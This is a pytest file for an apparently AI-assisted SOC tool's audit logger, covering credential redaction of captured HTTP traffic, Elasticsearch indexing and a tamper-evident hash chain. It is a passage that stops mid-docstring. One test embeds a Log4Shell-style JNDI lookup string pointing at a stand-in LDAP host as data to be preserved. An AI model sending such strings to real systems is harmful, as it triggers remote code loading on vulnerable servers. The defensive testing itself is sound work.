"""Tests for :mod:`soc_ai.audit`."""

from __future__ import annotations

import base64
import json
import logging
import re
from datetime import UTC, datetime
from typing import Any
from unittest.mock import AsyncMock, patch

import pytest
from elastic_transport import ObjectApiResponse
from soc_ai.audit.chain import GENESIS_PREV_HASH, compute_hash, verify_chain
from soc_ai.audit.logger import AuditLogger, AuditWriteError
from soc_ai.audit.redact import redact_text, redact_value
from soc_ai.audit.schemas import AuditEvent
from soc_ai.config import Settings
from soc_ai.so_client.elastic import ElasticClient

from tests.es_doubles import CreateSemantics


def _es9_shard_failure_if_id_sort(sort: Any) -> dict[str, Any] | None:
    """Mirror real ES 9's refusal to sort on ``_id`` — see the twin helper (and its
    full rationale) in ``tests/test_audit_verify.py``.

    ``_ensure_chain_head``'s recovery search sorts only on ``seq`` DESC (no
    ``_id`` tiebreak — unlike the ``_id`` tiebreak :mod:`soc_ai.audit.verify`
    used to send), so every test below routing through :class:`_CapturingES`
    exercises this and stays green: proof this read path is NOT a member of the
    ES 9 ``id_field_data`` bug class, not just an assertion of it.
    """
    if not isinstance(sort, list) or not any(
        isinstance(clause, dict) and "_id" in clause for clause in sort
    ):
        return None
    return {
        "took": 4,
        "timed_out": False,
        "_shards": {
            "total": 76,
            "successful": 18,
            "skipped": 0,
            "failed": 58,
            "failures": [
                {
                    "shard": 0,
                    "index": "soc-ai-audit-000001",
                    "reason": {
                        "type": "illegal_argument_exception",
                        "reason": (
                            "Fielddata access on the _id field is disallowed, you can "
                            "re-enable it by updating the dynamic cluster setting: "
                            "indices.id_field_data.enabled"
                        ),
                    },
                }
            ],
        },
        "hits": {"hits": []},
    }


class _CapturingES:
    """Minimal in-memory ES double for hash-chain tests.

    Captures every indexed body (so we can recover the stored records) and
    serves them back via ``search`` so a fresh :class:`AuditLogger` can recover
    the chain head on restart. ``index`` may be told to raise to simulate an ES
    outage, and otherwise honours ``op_type=create`` against the deterministic
    ``_id`` the logger claims each seq under (:mod:`tests.es_doubles`), because
    a double that accepts a duplicate the real cluster refuses is testing a
    grid nobody runs. ``search`` enforces the ES 9 ``_id``-sort restriction (see
    :func:`_es9_shard_failure_if_id_sort`) exactly where a real cluster would.
    """

    def __init__(self, *, fail: bool = False) -> None:
        self.docs: list[dict[str, Any]] = []
        self.fail = fail
        self.created = CreateSemantics()
        self.indices = AsyncMock()  # put_index_template etc. are no-ops

    async def index(
        self,
        *,
        index: str,
        body: dict[str, Any],
        id: str | None = None,
        op_type: str | None = None,
    ) -> None:
        if self.fail:
            raise RuntimeError("ES down")
        self.created.claim(index, id, op_type, body)
        self.docs.append(body)

    async def mget(self, *, index: str, ids: list[str]) -> dict[str, Any]:
        return self.created.mget(index, ids)

    async def search(self, *, index: str, body: dict[str, Any]) -> dict[str, Any]:
        failure = _es9_shard_failure_if_id_sort(body.get("sort"))
        if failure is not None:
            return failure
        chained = [d for d in self.docs if d.get("seq") is not None]
        if not chained:
            return {"hits": {"hits": []}}
        top = max(chained, key=lambda d: d["seq"])
        return {"hits": {"hits": [{"_source": top}]}}


def _logger_with(es: _CapturingES, settings: Settings) -> AuditLogger:
    with patch("soc_ai.so_client.elastic.AsyncElasticsearch", return_value=es):
        elastic = ElasticClient(settings)
    return AuditLogger(settings, elastic)


# =====================================================================
# Redactor
# =====================================================================


def test_redact_text_aws_access_key() -> None:
    out, modified = redact_text("aws AKIAIOSFODNN7EXAMPLE in env")
    assert "[REDACTED:aws_access_key]" in out
    assert "AKIAIOSFODNN7EXAMPLE" not in out
    assert modified


def test_redact_text_github_token() -> None:
    out, modified = redact_text("token: ghp_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa")
    assert "[REDACTED:github_token]" in out
    assert modified


def test_redact_text_jwt() -> None:
    jwt = (
        "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0"
        ".SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"
    )
    out, modified = redact_text(f"Authorization: Bearer {jwt}")
    assert "[REDACTED:jwt]" in out
    assert modified


def test_redact_text_email() -> None:
    out, modified = redact_text("contact alice@example.com please")
    assert "[REDACTED:email]" in out
    assert modified


def test_redact_text_no_match_returns_unchanged() -> None:
    out, modified = redact_text("nothing sensitive here")
    assert out == "nothing sensitive here"
    assert not modified


def test_redact_text_scai_api_token() -> None:
    out, modified = redact_text("auth via scai_abcdefghijklmnopqrstuvwxyz0123456789")
    assert "[REDACTED:scai_token]" in out
    assert "scai_abcdefghijklmnopqrstuvwxyz0123456789" not in out
    assert modified


def test_redact_text_bearer_authorization() -> None:
    out, modified = redact_text("Authorization: Bearer abc123.def-456_token")
    assert "[REDACTED:bearer]" in out
    assert "abc123.def-456_token" not in out
    assert modified


def test_redact_text_session_token_header() -> None:
    out, modified = redact_text("X-Session-Token: s3cr3t-session-value-xyz")
    assert "[REDACTED:session_token]" in out
    assert "s3cr3t-session-value-xyz" not in out
    assert modified


def test_redact_text_key_value_secret() -> None:
    for line in (
        "password=hunter2",
        "api_key: AKfancyvalue99",
        "secret = topsecretvalue",
        "pwd:letmein",
    ):
        out, modified = redact_text(line)
        assert "[REDACTED:secret]" in out, line
        assert modified, line


def test_redact_text_multiword_secret_fully_masked() -> None:
    """A secret value with spaces is redacted in FULL, not just its first token —
    else the bulk of a passphrase leaks verbatim into the shared ES cluster."""
    out, modified = redact_text("password = correct horse battery staple")
    assert modified
    assert "[REDACTED:secret]" in out
    assert "horse" not in out
    assert "battery" not in out
    assert "staple" not in out


def test_redact_text_multiword_secret_stops_at_delimiter() -> None:
    """The value capture stops at a natural field delimiter so a following,
    non-secret field isn't swallowed into the redaction."""
    out, _ = redact_text("password = my long pass, user=bob")
    assert "[REDACTED:secret]" in out
    assert "long" not in out
    assert "user=bob" in out


def test_redact_value_dict_recursive() -> None:
    payload = {
        "args": {"comment": "please contact alice@example.com"},
        "ids": ["abc", "def"],
    }
    out, modified = redact_value(payload)
    assert modified
    assert "[REDACTED:email]" in out["args"]["comment"]
    assert out["ids"] == ["abc", "def"]


def test_redact_value_list_of_strings() -> None:
    out, modified = redact_value(["plain", "alice@example.com", "bob"])
    assert modified
    assert "[REDACTED:email]" in out[1]


def test_redact_value_non_string_passthrough() -> None:
    out, modified = redact_value(42)
    assert out == 42
    assert not modified


# =====================================================================
# Credentials of captured traffic (panel of 1.6.2, M14)
# =====================================================================

_CAPTURED = (
    "POST /login?key=urlkey123&x=1 HTTP/1.1\r\n"
    "Host: portal.example\r\n"
    "Authorization: Basic dXNlcjpwYXNzd29yZA==\r\n"
    "Cookie: sid=cookieval456\r\n"
    "X-Api-Token: tokenval789\r\n"
    "X-Session-Token: sessval321\r\n"
    "\r\n"
    "user=jdoe&password=Hunter2pw\r\n"
)
_CAPTURED_SECRETS = (
    "urlkey123",
    "dXNlcjpwYXNzd29yZA",
    "cookieval456",
    "tokenval789",
    "sessval321",
    "Hunter2pw",
)
# A marker that a later pattern cut in two.
_BROKEN_MARKER = re.compile(
    r"\[credential removed(?!, \d+ characters?\])|\](?:, \d+ characters?\])|\] ?removed,"
)


def _assert_no_secret(text: str) -> None:
    for secret in _CAPTURED_SECRETS:
        assert secret not in text, f"{secret} is still in {text}"
    assert not _BROKEN_MARKER.search(text), text


@pytest.mark.asyncio
async def test_the_index_gets_no_credential_of_captured_traffic(
    settings_with_misp: Settings,
) -> None:
    from soc_ai.tools.decode_payload import decode_payload

    settings = settings_with_misp.model_copy(update={"audit_redact": True})
    es = _CapturingES()
    logger = _logger_with(es, settings)
    encoded = base64.b64encode(_CAPTURED.encode()).decode()
    await logger.log_kind(
        "s", "enriched_alert_context", {"alert": {"payload_printable": _CAPTURED}}, user="admin"
    )
    # The two forms of t_decode_payload: the argument and the decoded result.
    await logger.log_kind(
        "s", "tool_call", {"tool_name": "t_decode_payload", "args": {"data": encoded}}
    )
    facts = await decode_payload(encoded)
    assert "Authorization" in facts.preview
    await logger.log_kind("s", "tool_result", {"result": facts.model_dump()})
    await logger.log_kind("s", "tool_result", {"result": {"payload": encoded}})

    for doc in es.docs:
        text = json.dumps(doc["payload"], ensure_ascii=False)
        # The value of a base64 argument stays readable: it is encoded again.
        for run in re.findall(r"[A-Za-z0-9+/]{40,}={0,2}", text):
            _assert_no_secret(base64.b64decode(run).decode("latin-1"))
        _assert_no_secret(text)
        assert doc["redacted"] is True
    ok, broken = verify_chain(es.docs)
    assert (ok, broken) == (True, None)


def test_a_header_pair_and_a_json_text_lose_their_credential() -> None:
    pair = {"name": "Cookie", "value": "sid=cookieval456"}
    text = json.dumps(
        {
            "http": {"request_headers": [pair]},
            "uri": "/a?password=Hunter2pw&x=1",
            "owner": {"alice@example.com": 3},
            "sid": 2029,
        }
    )
    out, modified = redact_value({"headers": [pair], "message": text, "event_id": "abc"})
    assert modified
    _assert_no_secret(json.dumps(out))
    assert "alice@example.com" not in out["message"]
    # The text is still the same JSON, so a reader can open it.
    opened = json.loads(out["message"])
    assert opened["uri"] == "/a?password=[REDACTED:secret]"
    assert opened["http"]["request_headers"][0]["name"] == "Cookie"
    assert opened["sid"] == 2029
    assert out["event_id"] == "abc"


def test_a_header_pair_in_a_cut_json_text_loses_its_credential() -> None:
    cut = '{"request_headers": [{"name": "Cookie", "value": "sid=cookieval456"}, {"na [truncated]'
    out, modified = redact_value({"message": cut})
    assert modified
    _assert_no_secret(out["message"])


@pytest.mark.parametrize(
    "encode",
    [
        lambda raw: base64.b64encode(raw).decode(),
        lambda raw: base64.encodebytes(raw).decode(),
        lambda raw: raw.hex(),
        lambda raw: raw.hex(" "),
        # A clipped tool result: the run ends at any character.
        lambda raw: base64.b64encode(raw + b"\r\nend of the body").decode()[:-9] + " [truncated]",
    ],
)
def test_an_encoded_payload_loses_its_credentials_and_keeps_the_rest(encode: Any) -> None:
    raw = b"\x00\x01\xff" + _CAPTURED.encode()
    out, modified = redact_value({"payload": encode(raw)})
    assert modified
    body = "".join(out["payload"].removesuffix(" [truncated]").split())
    decoded = (
        bytes.fromhex(body)
        if re.fullmatch(r"[0-9a-f]+", body)
        else base64.b64decode(body + "=" * (-len(body) % 4))
    ).decode("latin-1")
    assert decoded.startswith("\x00\x01\xffPOST /login")
    assert "Host: portal.example" in decoded
    _assert_no_secret(decoded)


def test_a_value_with_no_credential_stays_byte_for_byte() -> None:
    """The control: an encoded payload, a hash, a path, and a JSON text with its own layout."""
    value = {
        "payload": base64.b64encode(b"GET /index.html HTTP/1.1\r\nHost: a.example\r\n").decode(),
        "sha256": "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
        "path": "/usr/share/zeek/scripts/base/protocols/http",
        "message": '{"a":1,  "b": [1.50, null]}',
        "binary": base64.b64encode(bytes(range(256))).decode(),
        "prose": "The analyst read the header and the cookie of the request",
        "tuple": ("a", 1),
    }
    out, modified = redact_value(value)
    assert out == value
    assert modified is False


def test_a_marker_stays_whole_after_the_key_value_patterns() -> None:
    marker = "[credential removed, 7 characters]"
    assert redact_text(f"password={marker}")[0] == "password=[REDACTED:secret]"
    assert redact_text(f"X-Session-Token: {marker}\r\nHost: a")[0] == (
        "X-Session-Token: [REDACTED:session_token]\r\nHost: a"
    )
    assert redact_text("password = correct horse battery staple, user=bob")[0] == (
        "password=[REDACTED:secret], user=bob"
    )


def test_a_deeply_nested_json_text_does_not_break_the_redaction() -> None:
    out, modified = redact_value({"message": "[" * 5000 + "]" * 5000, "p": "password=Hunter2pw"})
    assert modified
    assert "Hunter2pw" not in out["p"]


# The review of the lane: the forms that the first version kept.


def _dump(value: Any) -> str:
    return json.dumps(value, ensure_ascii=False)


@pytest.mark.parametrize(
    "text",
    [
        '{"/login?password=SECRETV":3}',
        '{"GET /?api_key=SECRETV":3}',
        '{"X-Session-Token: SECRETV":3}',
        '{"uri":"/a?password=SECRETV","uri":""}',
        '{"password":"SECRETV","password":""}',
        '{"a":[{"Cookie":"SECRETV","Cookie":""}]}',
        # The name ends with its sign in the key, and the value is the credential.
        '{"password=":"SECRETV"}',
        '{"x-session-token: ":{"v":"SECRETV"}}',
        # A key that is a JSON text itself.
        '{"{\\"password\\":\\"SECRETV\\"}":1}',
    ],
)
def test_a_credential_in_a_key_leaves_the_record(text: str) -> None:
    out, modified = redact_value({"message": text})
    assert modified
    assert "SECRETV" not in out["message"]
    # The same tree as a payload that is no text.
    tree, modified = redact_value(json.loads(text.replace(',"uri":""', "")))
    assert "SECRETV" not in _dump(tree)


def test_two_keys_that_become_equal_keep_both_values() -> None:
    out, _ = redact_value({"/a?password=one": 3, "/a?password=two": 4, "plain": 5})
    assert sorted(out.values()) == [3, 4, 5]
    assert "one" not in _dump(out)
    assert "two" not in _dump(out)


_DIGEST = 'Digest username="jdoe", realm="r", uri="/a", response="SECRETV"'


@pytest.mark.parametrize(
    "header",
    [
        'Cookie: sid="SECRETV"; a=b',
        'Cookie: "SECRETV"',
        "Cookie: a='x'; sid='SECRETV'",
        'Cookie: prefs={"a":"b","token":"SECRETV"}; sid=SECRETV',
        f"Authorization: {_DIGEST}",
        f"Proxy-Authorization: {_DIGEST}",
        'Authorization: Digest username="CORP\\nina", response="SECRETV"',
        'Authorization: Digest username="CORP\\nina : x", response="SECRETV"',
        # A header can go on in the next line, after a space or a tab.
        'Authorization: Digest username="jdoe",\r\n response="SECRETV"',
        'Authorization: Digest username="jdoe",\r\n\trealm="r",\r\n  response="SECRETV"',
        "Cookie: a=b;\n sid=SECRETV",
        'X-Api-Token: "SECRETV"',
        'PASS ab"SECRETV',
        'a001 LOGIN "jdoe" "SECRETV"',
    ],
)
def test_a_quoted_part_of_a_login_leaves_the_record(header: str) -> None:
    raw = f"GET /a HTTP/1.1\r\n{header}\r\nHost: portal.example\r\n\r\n"
    once = json.dumps({"payload_printable": raw, "next": "kept"})
    twice = json.dumps({"message": once, "next": "kept"})
    forms = {
        "raw": raw,
        "alone": header,
        "json": once,
        "cut json": once[:-1] + " [truncated]",
        "cut in the value": once[: once.index("SECRETV") + 7],
        "cut json in json": twice[:-1] + " [truncated]",
        "repr": repr({"payload_printable": raw, "next": "kept"}),
    }
    if "prefs=" in header:
        # A quote, a comma, and a quote end the field in this form.
        del forms["repr"]
    for form, text in forms.items():
        out, modified = redact_value({"message": text})
        assert modified, form
        assert "SECRETV" not in out["message"], (form, out["message"])
        if form not in ("alone", "cut in the value"):
            assert "Host: portal.example" in out["message"], (form, out["message"])
        if "json" in form or form == "repr":
            assert out["message"].count("kept") == text.count("kept"), (form, out["message"])
        assert redact_value(out) == (out, False), form


@pytest.mark.parametrize(
    "item",
    [
        {"name": "Authorization", "value": _DIGEST},
        {"name": "Cookie", "value": 'sid="SECRETV"; a=b'},
        {"authorization": _DIGEST},
        {"Cookie": ['sid="SECRETV"']},
        {"password": 'ab"SECRETV'},
        {"x-api-token": 'ab"SECRETV'},
    ],
)
def test_a_quoted_part_in_a_cut_json_text_leaves_the_record(item: dict[str, Any]) -> None:
    once = json.dumps({"headers": [item, {"name": "Host", "value": "kept"}]})
    twice = json.dumps({"message": once})
    for text in (once[:-1], twice[:-1], json.dumps({"m": twice})[:-1], "body: " + once, repr(item)):
        out, modified = redact_value({"message": text})
        assert modified
        assert "SECRETV" not in out["message"], out["message"]
        assert out["message"].count("kept") == text.count("kept")
    cut = once[: once.index("SECRETV") + 7]
    assert "SECRETV" not in redact_value({"message": cut})[0]["message"]


def test_a_quoted_header_of_curl_and_a_quoted_attribute_leave_the_record() -> None:
    text = 'curl -H "Cookie: sid=\\"SECRETV\\"" -H \'X-Auth-Token: "SECRETV"\' https://a.example/x'
    out = redact_value({"command_line": text})[0]["command_line"]
    assert "SECRETV" not in out
    assert out.endswith("https://a.example/x")
    out = redact_value({"m": '<login user="jdoe" pass="SECRETV" host="kept"/>'})[0]["m"]
    assert "SECRETV" not in out
    assert 'user="jdoe"' in out
    assert 'host="kept"' in out


def test_the_response_of_a_digest_with_a_full_url_leaves_the_record() -> None:
    """A URL is the mark of an exploit, and a proxy login holds one as its uri."""
    digest = f'Digest username="jdoe", uri="http://a.example/", response="{"0a" * 16}"'
    for value in ({"Proxy-Authorization": digest}, f"Proxy-Authorization: {digest}\r\nHost: a"):
        out, _ = redact_value({"m": value})
        assert "0a0a" not in _dump(out)


def test_a_value_with_the_mark_of_an_exploit_stays_in_a_quoted_header() -> None:
    text = 'Cookie: sid="SECRETV"; x="${jndi:ldap://a.example/x}"\r\nHost: a'
    out = redact_value({"m": text})[0]["m"]
    assert "SECRETV" not in out
    assert "${jndi:ldap://a.example/x}" in out


@pytest.mark.parametrize("pad", ["", "?", "??>", "???~"])
def test_each_common_form_of_an_encoded_payload_is_opened(pad: str) -> None:
    raw = f"user=jdoe&x={pad}\xff\xfe&password=SECRETV\r\nHost: a.example\r\n".encode("latin-1")
    plain = base64.b64encode(raw).decode()
    url = base64.urlsafe_b64encode(raw).decode()
    forms = [
        plain,
        url,
        url.rstrip("="),
        f"http://a.example/x/{plain}",
        f"GET /a-b/x_y/{url.rstrip('=')} HTTP/1.1",
        f"payload-{plain}",
        raw.hex(":"),
        raw.hex("-"),
        "0x" + raw.hex(),
        "".join(f"\\x{b:02x}" for b in raw),
        ", ".join(f"0x{b:02X}" for b in raw),
        "dump " + raw.hex(" ") + " end",
    ]
    for text in forms:
        out, modified = redact_value({"payload": text})
        assert modified, text
        assert redact_value(out) == (out, False), text
        body = out["payload"]
        assert _hides(body, b"SECRETV"), body
    out = redact_value({"payload": forms[4]})[0]["payload"]
    assert out.startswith("GET /a-b/x_y/")
    assert out.endswith(" HTTP/1.1")
    assert "=" not in out


def _hides(body: str, secret: bytes) -> bool:
    """No base64 decode at any offset, and no hex decode, gives *secret*."""
    digits = re.sub(r"0x|\\x|[^0-9a-fA-F]", "", body)
    if secret.hex() in digits.lower():
        return False
    compact = body.replace("-", "+").replace("_", "/")
    for run in re.findall(r"[A-Za-z0-9+/]{16,}", compact):
        for start in range(4):
            part = run[start:]
            part = part[: len(part) // 4 * 4]
            if secret in base64.b64decode(part):
                return False
    return True


def test_an_indented_line_after_a_login_stays_when_it_is_no_part_of_it() -> None:
    for raw, kept in (
        ("GET / HTTP/1.1\r\n Cookie: a=SECRETV\r\n Host: portal.example", "Host: portal.example"),
        ("USER jdoe\r\nPASS SECRETV\r\n 230 logged on", "230 logged on"),
    ):
        for text in (raw, json.dumps({"a": raw}), json.dumps({"a": raw})[:-1]):
            out, _ = redact_value({"message": text})
            assert "SECRETV" not in out["message"], text
            assert kept in out["message"], out["message"]


_NUMBER_KEYS = ("newPassword", "password2", "userpassword", "pwd", "pw", "api_key", "apikey")


def test_a_numeric_password_leaves_the_record() -> None:
    for value in (
        {"password": 123456789},
        {"message": '{"password":123456789}'},
        {"message": '{"a":{"user_password": 123456789, "b": "cut'},
        {"password": {"value": [123456789]}},
        {"name": "password", "value": 123456789},
        *({key: 123456789} for key in _NUMBER_KEYS),
        *({"message": f'{{"{key}": 123456789, "b": "cut'} for key in _NUMBER_KEYS),
    ):
        out, modified = redact_value(value)
        assert modified
        assert "123456789" not in _dump(out)
    # The control: a count, a flag, and a number under another key stay.
    value = {"pass": 12, "password": None, "password_set": True, "secret": False, "sid": 2029}
    assert redact_value(value) == (value, False)


# =====================================================================
# AuditEvent schema
# =====================================================================


def test_audit_event_defaults() -> None:
    ev = AuditEvent(session_id="s1", kind="tool_call", payload={"x": 1})
    assert ev.user == "unknown"
    assert ev.redacted is False
    assert isinstance(ev.timestamp, datetime)


# =====================================================================
# AuditLogger
# =====================================================================


@pytest.mark.asyncio
async def test_audit_logger_writes_to_the_monthly_index(settings_kratos: Settings) -> None:
    """One index per UTC month. A daily index cost the grid a shard a day."""
    fake_es = AsyncMock()
    fake_es.index = AsyncMock()
    with patch("soc_ai.so_client.elastic.AsyncElasticsearch", return_value=fake_es):
        elastic = ElasticClient(settings_kratos)

    logger = AuditLogger(settings_kratos, elastic)
    ev = AuditEvent(
        session_id="s1",
        kind="tool_call",
        payload={"tool": "ack_alert"},
        timestamp=datetime(2026, 5, 7, 12, 0, 0, tzinfo=UTC),
    )
    await logger.log(ev)

    fake_es.index.assert_awaited_once()
    call = fake_es.index.call_args.kwargs
    assert call["index"] == "soc-ai-audit-2026.05"
    assert call["body"]["session_id"] == "s1"


@pytest.mark.asyncio
async def test_audit_logger_redacts_when_enabled(
    settings_with_misp: Settings,
) -> None:
    """AUDIT_REDACT=true scrubs payload + reasoning_trace, sets redacted=True."""
    settings_redact = settings_with_misp.model_copy(update={"audit_redact": True})

    fake_es = AsyncMock()
    fake_es.index = AsyncMock()
    with patch("soc_ai.so_client.elastic.AsyncElasticsearch", return_value=fake_es):
        elastic = ElasticClient(settings_redact)

    logger = AuditLogger(settings_redact, elastic)
    ev = AuditEvent(
        session_id="s1",
        kind="llm_response",
        payload={"content": "ping alice@example.com"},
        reasoning_trace="thinking about bob@example.com",
    )
    await logger.log(ev)

    body = fake_es.index.call_args.kwargs["body"]
    assert "[REDACTED:email]" in body["payload"]["content"]
    assert "[REDACTED:email]" in body["reasoning_trace"]
    assert body["redacted"] is True


@pytest.mark.asyncio
async def test_audit_logger_swallows_es_failure(settings_kratos: Settings) -> None:
    """An ES failure must NOT crash the investigation - just log and drop."""
    fake_es = AsyncMock()
    fake_es.index = AsyncMock(side_effect=RuntimeError("ES down"))
    with patch("soc_ai.so_client.elastic.AsyncElasticsearch", return_value=fake_es):
        elastic = ElasticClient(settings_kratos)

    logger = AuditLogger(settings_kratos, elastic)
    ev = AuditEvent(session_id="s1", kind="tool_call", payload={})
    # Must not raise
    await logger.log(ev)


@pytest.mark.asyncio
async def test_audit_logger_installs_flattened_template_once(settings_kratos: Settings) -> None:
    """The payload.result object-vs-scalar mapping conflict is fixed by a
    composable template mapping `payload` as `flattened`, installed once."""
    fake_es = AsyncMock()
    fake_es.index = AsyncMock()
    fake_es.indices.put_index_template = AsyncMock()
    with patch("soc_ai.so_client.elastic.AsyncElasticsearch", return_value=fake_es):
        elastic = ElasticClient(settings_kratos)
    logger = AuditLogger(settings_kratos, elastic)

    # Two events whose payload.result differs in type (object then scalar) — the
    # exact conflict the template resolves.
    await logger.log(AuditEvent(session_id="s", kind="tool_call", payload={"result": {"x": 1}}))
    await logger.log(AuditEvent(session_id="s", kind="tool_call", payload={"result": "ok"}))

    fake_es.indices.put_index_template.assert_awaited_once()  # once, not per-log
    kw = fake_es.indices.put_index_template.call_args.kwargs
    assert kw["name"] == "soc-ai-audit-template"
    assert kw["index_patterns"] == ["soc-ai-audit-*"]
    assert kw["template"]["mappings"]["properties"]["payload"]["type"] == "flattened"
    # Replicas pinned to 0: the target is a single-node Security Onion ES. Left
    # unset, ES defaults to 1, the replica can never allocate (`same_shard`
    # decider), and every daily index holds the cluster yellow — which blocks
    # `soup` on its green-cluster precondition.
    assert kw["template"]["settings"]["index"]["number_of_replicas"] == 0
    assert fake_es.index.await_count == 2  # both events still indexed


@pytest.mark.asyncio
async def test_audit_logger_template_failure_does_not_break_log(settings_kratos: Settings) -> None:
    """A template-install failure (e.g. no privilege) must not stop the write."""
    fake_es = AsyncMock()
    fake_es.index = AsyncMock()
    fake_es.indices.put_index_template = AsyncMock(side_effect=RuntimeError("forbidden"))
    with patch("soc_ai.so_client.elastic.AsyncElasticsearch", return_value=fake_es):
        elastic = ElasticClient(settings_kratos)
    logger = AuditLogger(settings_kratos, elastic)

    await logger.log(AuditEvent(session_id="s", kind="tool_call", payload={}))
    fake_es.index.assert_awaited_once()  # write still happened despite template failure


@pytest.mark.asyncio
async def test_audit_logger_log_kind_helper(settings_kratos: Settings) -> None:
    fake_es = AsyncMock()
    fake_es.index = AsyncMock()
    with patch("soc_ai.so_client.elastic.AsyncElasticsearch", return_value=fake_es):
        elastic = ElasticClient(settings_kratos)

    logger = AuditLogger(settings_kratos, elastic)
    await logger.log_kind(
        "s1",
        "llm_request",
        {"prompt": "x"},
        model_alias="heavy",
        reasoning_mode="full",
    )

    body = fake_es.index.call_args.kwargs["body"]
    assert body["kind"] == "llm_request"
    assert body["model_alias"] == "heavy"
    assert body["reasoning_mode"] == "full"


# =====================================================================
# AuditKind completeness — regression for live journal errors
# =====================================================================


def test_citation_validation_kind_is_valid() -> None:
    """Regression: orchestrator emits citation_validation audit events.

    Live journal error 2026-06-12: pydantic rejected input_value='citation_validation'.
    """
    ev = AuditEvent(kind="citation_validation", session_id="s", payload={})
    assert ev.kind == "citation_validation"


def test_all_orchestrator_kinds_are_valid() -> None:
    """Every kind the orchestrator passes to _ev() must be a valid AuditKind."""
    orchestrator_kinds = [
        # core flow
        "session_start",
        "alert_context",
        "enriched_alert_context",
        "classification",
        "triage_report",
        "done",
        "error",
        # citation validators
        "citation_validation",
        "citation_cap",
        "template_ceiling",
        "verdict_floor_rewrite",
        # coverage / rubric
        "coverage_cap",
        "rubric_derivation",
        # fast-path
        "fast_path_escalation",
        "fast_path_evidence_guard",
        "fast_path_verdict_cap",
        # icmp / targeted
        "icmp_solicited_downgrade",
        "targeted_dispatch",
        "targeted_tool_result",
        # decision helpers
        "decision_template_match",
        "recommended_actions_blocked",
        # retask
        "retask",
        "retask_skipped_no_closeable_gap",
        # tool / approval
        "tool_call",
        "tool_result",
        "approval_required",
        # transcripts / usage
        "investigation_transcript",
        "usage",
    ]
    for kind in orchestrator_kinds:
        ev = AuditEvent(kind=kind, session_id="s", payload={})  # type: ignore[arg-type]
        assert ev.kind == kind, f"AuditKind missing: {kind!r}"


# =====================================================================
# Tamper-evident hash chain
# =====================================================================


def test_audit_event_chain_fields_default_none() -> None:
    """Chain fields are None on a freshly-built event (backward compatible)."""
    ev = AuditEvent(session_id="s", kind="tool_call", payload={})
    assert ev.seq is None
    assert ev.prev_hash is None
    assert ev.hash is None


def test_verify_chain_ignores_legacy_records() -> None:
    """Records that predate the chain (no seq/hash) verify OK (treated as empty)."""
    legacy = [
        {"session_id": "s", "kind": "tool_call", "payload": {"a": 1}},
        {"session_id": "s", "kind": "tool_result", "payload": {"b": 2}},
    ]
    ok, broken = verify_chain(legacy)
    assert ok is True
    assert broken is None


@pytest.mark.asyncio
async def test_chain_of_n_events_verifies_ok(settings_kratos: Settings) -> None:
    """A chain of N successfully-written events verifies OK and is well-linked."""
    es = _CapturingES()
    logger = _logger_with(es, settings_kratos)

    for i in range(5):
        await logger.log_kind("s", "tool_call", {"i": i})

    assert len(es.docs) == 5
    # seq is 0..4, first prev_hash is genesis, each links to the prior hash.
    assert [d["seq"] for d in es.docs] == [0, 1, 2, 3, 4]
    assert es.docs[0]["prev_hash"] == GENESIS_PREV_HASH
    for prev, cur in zip(es.docs, es.docs[1:], strict=False):
        assert cur["prev_hash"] == prev["hash"]

    ok, broken = verify_chain(es.docs)
    assert ok is True
    assert broken is None


@pytest.mark.asyncio
async def test_tampering_middle_record_content_breaks_chain(
    settings_kratos: Settings,
) -> None:
    """Editing a middle record's content makes its recomputed hash mismatch."""
    es = _CapturingES()
    logger = _logger_with(es, settings_kratos)
    for i in range(5):
        await logger.log_kind("s", "tool_call", {"i": i})

    # Tamper: rewrite the payload of the record at seq=2 (leave its stored hash).
    es.docs[2]["payload"] = {"i": "ATTACKER-CHANGED"}

    ok, broken = verify_chain(es.docs)
    assert ok is False
    assert broken == 2


@pytest.mark.asyncio
async def test_deleting_record_breaks_chain(settings_kratos: Settings) -> None:
    """Deleting a record leaves a seq gap that verify_chain detects."""
    es = _CapturingES()
    logger = _logger_with(es, settings_kratos)
    for i in range(5):
        await logger.log_kind("s", "tool_call", {"i": i})

    del es.docs[2]  # drop seq=2; now 0,1,3,4 — gap at 2

    ok, broken = verify_chain(es.docs)
    assert ok is False
    # The record that should have been seq=2 is now seq=3 → first mismatch at 3.
    assert broken == 3


def test_es9_fake_chain_head_search_never_sorts_by_id() -> None:
    """Direct pin of the enforcement contract in :func:`_es9_shard_failure_if_id_sort`.

    Companion finding to the ``_id``-tiebreak fix in ``soc_ai/audit/verify.py``
    (found 2026-08-20, ES 9 ``id_field_data``): ``_ensure_chain_head``'s recovery
    search is the OTHER read path through the raw ``_client`` handle, and so the
    other suspect. Its sort is ``[{"seq": {"order": "desc"}}]`` — no ``_id`` — so
    it is NOT a member of that bug class; every test below routing through
    :class:`_CapturingES` stays green under this same enforcing fake, proving it
    rather than merely assuming it. This pins the fake's contract in isolation
    (mirrors the twin helper in ``tests/test_audit_verify.py``) so a future ``_id``
    tiebreak added here would be caught the same way.
    """
    id_sort = [{"seq": {"order": "desc"}}, {"_id": {"order": "desc"}}]
    failure = _es9_shard_failure_if_id_sort(id_sort)
    assert failure is not None
    assert failure["_shards"]["failed"] == 58

    seq_only_sort = [{"seq": {"order": "desc"}}]
    assert _es9_shard_failure_if_id_sort(seq_only_sort) is None


@pytest.mark.asyncio
async def test_chain_head_recovers_across_restart(settings_kratos: Settings) -> None:
    """A new logger reading the same ES continues the chain (no seq reset)."""
    es = _CapturingES()
    logger1 = _logger_with(es, settings_kratos)
    for i in range(3):
        await logger1.log_kind("s", "tool_call", {"i": i})
    assert [d["seq"] for d in es.docs] == [0, 1, 2]

    # Simulated restart: a fresh logger over the same ES recovers the head.
    logger2 = _logger_with(es, settings_kratos)
    await logger2.log_kind("s", "tool_call", {"i": 3})

    assert [d["seq"] for d in es.docs] == [0, 1, 2, 3]
    assert es.docs[3]["prev_hash"] == es.docs[2]["hash"]
    ok, broken = verify_chain(es.docs)
    assert ok is True
    assert broken is None


@pytest.mark.asyncio
async def test_chain_head_recovery_parses_the_real_transport_response_shape(
    settings_kratos: Settings,
) -> None:
    """Head recovery must survive what the REAL client returns, not just a dict.

    elasticsearch-py 8.x answers :class:`elastic_transport.ObjectApiResponse` —
    neither a ``dict`` nor a ``Mapping`` — and ``_top_source``'s tolerant
